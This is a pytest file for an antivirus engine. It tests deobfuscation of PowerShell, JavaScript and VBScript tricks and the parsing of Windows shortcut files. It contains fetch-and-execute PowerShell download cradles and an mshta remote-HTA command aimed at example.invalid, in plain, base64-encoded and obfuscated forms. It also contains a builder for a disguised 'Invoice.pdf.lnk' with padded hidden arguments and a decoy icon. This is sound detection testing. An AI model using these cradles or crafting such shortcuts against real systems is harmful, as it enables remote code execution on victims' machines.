"""Script deobfuscation (engine/deobfuscate.py) and Windows shortcuts (engine/lnk.py).

The "malicious" command lines point at example.invalid and are never run.
"""
from __future__ import annotations

import base64
import struct

import pytest

from aegis.config import Settings
from aegis.engine import content, deobfuscate, lnk, pipeline
from aegis.engine.features import FeatureDict
from aegis.engine.signatures import SignatureDB
from aegis.models import Verdict

CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"


@pytest.fixture
def env(tmp_path, monkeypatch):
    monkeypatch.setenv("AEGIS_DATA_DIR", str(tmp_path / "userdata"))
    return Settings(tmp_path / "settings.json"), SignatureDB()


def _skip_if_blocked(f):
    """The host antivirus may block a generated sample (it only has the *shape* of a threat)."""
    if f.verdict is Verdict.ERROR and f.reasons and f.reasons[0].startswith("Cannot read file"):
        pytest.skip(f"sample blocked by the host antivirus: {f.reasons[0][:80]}")
    return f


def scan(tmp_path, env, name, data):
    settings, db = env
    p = tmp_path / name
    p.write_bytes(data if isinstance(data, bytes) else data.encode())
    try:
        return _skip_if_blocked(pipeline.analyze_file(p, settings, db))
    finally:  # threat-shaped samples must not linger where the PC's own antivirus would report them
        try:
            p.unlink()
        except OSError:
            pass


def enc(cmd: str) -> str:
    return base64.b64encode(cmd.encode("utf-16-le")).decode()


# ----------------------------------------------------------------------------- deobfuscation
@pytest.mark.parametrize("src,expect,technique", [
    (f"powershell -nop -enc {enc(CRADLE)}", "DownloadString('http://example.invalid/a')", "PowerShell -EncodedCommand"),
    (f"powershell -ec {enc('Start-Process calc')}", "Start-Process calc", "PowerShell -EncodedCommand"),
    ("[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" +
     base64.b64encode(b"Invoke-WebRequest http://example.invalid").decode() + "'))",
     "Invoke-WebRequest http://example.invalid", "FromBase64String"),
    ("$c = [char]73+[char]69+[char]88", "'I'+'E'+'X'".replace("'+'", ""), "[char] codes"),
    ("-join [char[]](73,69,88)", "IEX", "[char[]] array"),
    ("& ('Down'+'load'+'String')", "'DownloadString'", "string concatenation"),
    ('x = Chr(87) & Chr(83) & "cript"', '"WScript"', "Chr() codes"),
    ("eval(String.fromCharCode(97,108,101,114,116))", 'eval("alert")', "String.fromCharCode"),
    ("unescape('%u0041%42%43')", '"ABC"', "unescape()"),
    ("var s = '\\x57\\x53\\u0063ript'", "WScript", "\\x / \\u escapes"),
    ("I`E`X (n`ew-ob`ject Net.WebClient)", "IEX (new-object Net.WebClient)", "PowerShell backticks"),
    ("c^m^d /c p^o^w^e^r^s^h^e^l^l", "cmd /c powershell", "cmd caret escapes"),
    ('<html><script language="VBScript">CreateObject("WScript.Shell").Run "calc"</script></html>',
     'CreateObject("WScript.Shell")', "HTA/WSF script blocks"),
])
def test_deobfuscation_techniques(src, expect, technique):
    out, used = deobfuscate.deobfuscate(src)
    assert expect in out and technique in used, (out, used)


def test_nested_encoding_is_unwrapped_within_pass_limit():
    inner = f"powershell -enc {enc(CRADLE)}"
    outer = f"powershell -enc {enc(inner)}"
    out, _ = deobfuscate.deobfuscate(outer)
    assert "DownloadString" in out


def test_plain_text_untouched_and_bounded():
    assert deobfuscate.deobfuscate("Get-ChildItem C:\\ | Sort-Object Length") == (
        "Get-ChildItem C:\\ | Sort-Object Length", [])
    big = "'a'+'b';" * 300_000  # 2.4 MB of concatenations
    out, used = deobfuscate.deobfuscate(big)
    assert len(out) <= deobfuscate.MAX_OUTPUT and "string concatenation" in used


def test_to_text_handles_utf16():
    assert deobfuscate.to_text("Write-Host hi".encode("utf-16")) == "Write-Host hi"
    assert deobfuscate.to_text("Write-Host hi".encode("utf-16-le")) == "Write-Host hi"
    assert deobfuscate.to_text(b"caf\xe9") == "caf\xe9"


def test_decoded_payload_reaches_the_verdict(tmp_path, env):
    # the raw text shows no download or IEX: only the encoded command reveals it
    f = scan(tmp_path, env, "update.ps1", f"$x = 'powershell -nop -enc {enc(CRADLE)}'\r\n")
    h = f.layers["heuristic"]
    assert any("revealed hidden" in r for r in h.reasons), h.reasons
    assert any("Aegis_PowerShell_Download_Cradle" in r for r in h.reasons)
    assert f.verdict in (Verdict.SUSPICIOUS, Verdict.MALICIOUS)


def test_concatenated_cradle_is_revealed():
    feats = FeatureDict()
    feats["is_script"] = 1.0
    text = "$w = New-Object ('Net.'+'WebClient'); $s = $w.('Download'+'String')('http://example.invalid'); " \
           "& ('I'+'EX') $s"
    derived = content.analyze("x.ps1", text.encode(), feats)
    assert feats.get("download_exec") == 1.0
    assert any(s["key"] == "decoded_payload" for s in feats.meta["signals"])
    assert derived and derived[0][0] == "decoded script"


def test_benign_script_stays_clean(tmp_path, env):
    f = scan(tmp_path, env, "backup.ps1", "Copy-Item C:\\Data D:\\Backup -Recurse\r\nWrite-Host 'done'\r\n")
    assert f.verdict is Verdict.CLEAN and f.layers["heuristic"].score == 0


# ----------------------------------------------------------------------------- LNK
LNK_CLSID = bytes.fromhex("0114020000000000c000000000000046")


def _sd(s: str) -> bytes:
    return struct.pack("<H", len(s)) + s.encode("utf-16-le")


def build_lnk(target: str = PS, args: str = "", icon: str = "", show: int = 1, env_target: str = "") -> bytes:
    flags = 0x80 | 0x02
    if args:
        flags |= 0x20
    if icon:
        flags |= 0x40
    hdr = struct.pack("<I16sIIQQQIiIHHII", 0x4C, LNK_CLSID, flags, 0x20, 0, 0, 0, 0, 0, show, 0, 0, 0, 0)
    vol = struct.pack("<IIII", 0x11, 3, 0x1234, 0x10) + b"\0"
    base = target.encode("latin-1") + b"\0"
    li_hdr = 0x1C
    vol_off = li_hdr
    base_off = vol_off + len(vol)
    suffix_off = base_off + len(base)
    body = vol + base + b"\0"
    li = struct.pack("<7I", li_hdr + len(body), li_hdr, 1, vol_off, base_off, 0, suffix_off) + body
    sd = b""
    if args:
        sd += _sd(args)
    if icon:
        sd += _sd(icon)
    extra = b""
    if env_target:
        extra = struct.pack("<II", 0x314, 0xA0000001) + env_target.encode("latin-1").ljust(260, b"\0") + \
            env_target.encode("utf-16-le").ljust(520, b"\0")
    return hdr + li + sd + extra + b"\0\0\0\0"


def test_lnk_parse_fields():
    data = build_lnk(args="-nop -w hidden -c Write-Host hi", icon="C:\\icons\\doc.pdf", show=7)
    sc = lnk.parse(data)
    assert not sc.errors, sc.errors
    assert sc.target == PS and sc.target_name == "powershell.exe"
    assert sc.arguments == "-nop -w hidden -c Write-Host hi" and sc.icon_location == "C:\\icons\\doc.pdf"
    assert sc.show_command == 7


def test_lnk_env_target_block():
    data = build_lnk(target="", env_target="%windir%\\system32\\mshta.exe", args="http://example.invalid/x.hta")
    sc = lnk.parse(data)
    assert sc.target_name == "mshta.exe"
    assert {s["key"] for s in lnk.signals(sc)} >= {"lnk_lolbin", "lnk_download"}


def test_malicious_lnk_is_suspicious(tmp_path, env):
    args = " " * 120 + f"-nop -w hidden -c {CRADLE}"
    data = build_lnk(args=args, icon="C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", show=7)
    sc = lnk.parse(data)
    assert {s["key"] for s in lnk.signals(sc)} == {"lnk_lolbin", "lnk_download", "lnk_hidden", "lnk_padding",
                                                   "lnk_decoy_icon"}
    f = scan(tmp_path, env, "Invoice.pdf.lnk", data)
    assert f.verdict is Verdict.SUSPICIOUS and f.threat_name.startswith("Heur:LNK/")


def test_encoded_lnk(tmp_path, env):
    sc = lnk.parse(build_lnk(args=f"-enc {enc(CRADLE)}"))
    assert "lnk_encoded" in {s["key"] for s in lnk.signals(sc)}
    feats = FeatureDict()
    derived = content.analyze("x.lnk", build_lnk(args=f"-enc {enc(CRADLE)}"), feats)
    assert feats["is_lnk"] == 1.0 and any("DownloadString" in d.decode() for _, d in derived)


@pytest.mark.parametrize("target,args", [(PS, ""), ("C:\\Program Files\\App\\app.exe", "--profile work"),
                                         ("C:\\Windows\\System32\\cmd.exe", "")])
def test_ordinary_shortcuts_are_clean(tmp_path, env, target, args):
    data = build_lnk(target=target, args=args, icon="C:\\Windows\\System32\\shell32.dll")
    assert lnk.signals(lnk.parse(data)) == []
    assert scan(tmp_path, env, "App.lnk", data).verdict is Verdict.CLEAN


@pytest.mark.parametrize("cut", [0x10, 0x4C, 0x60, 0x90, 0xB0])
def test_truncated_lnk_never_raises(tmp_path, env, cut):
    data = build_lnk(args="-c Write-Host hi", icon="x.ico")[:cut]
    sc = lnk.parse(data)
    assert isinstance(sc.errors, list)
    assert scan(tmp_path, env, f"t{cut}.lnk", data).verdict is not Verdict.ERROR


def test_lnk_huge_string_count_bounded():
    data = bytearray(build_lnk(args="abc"))
    # claim 65535 characters of arguments; the parser must just read what is there
    i = data.find("abc".encode("utf-16-le")) - 2
    struct.pack_into("<H", data, i, 0xFFFF)
    sc = lnk.parse(bytes(data))
    assert sc.arguments.startswith("abc")
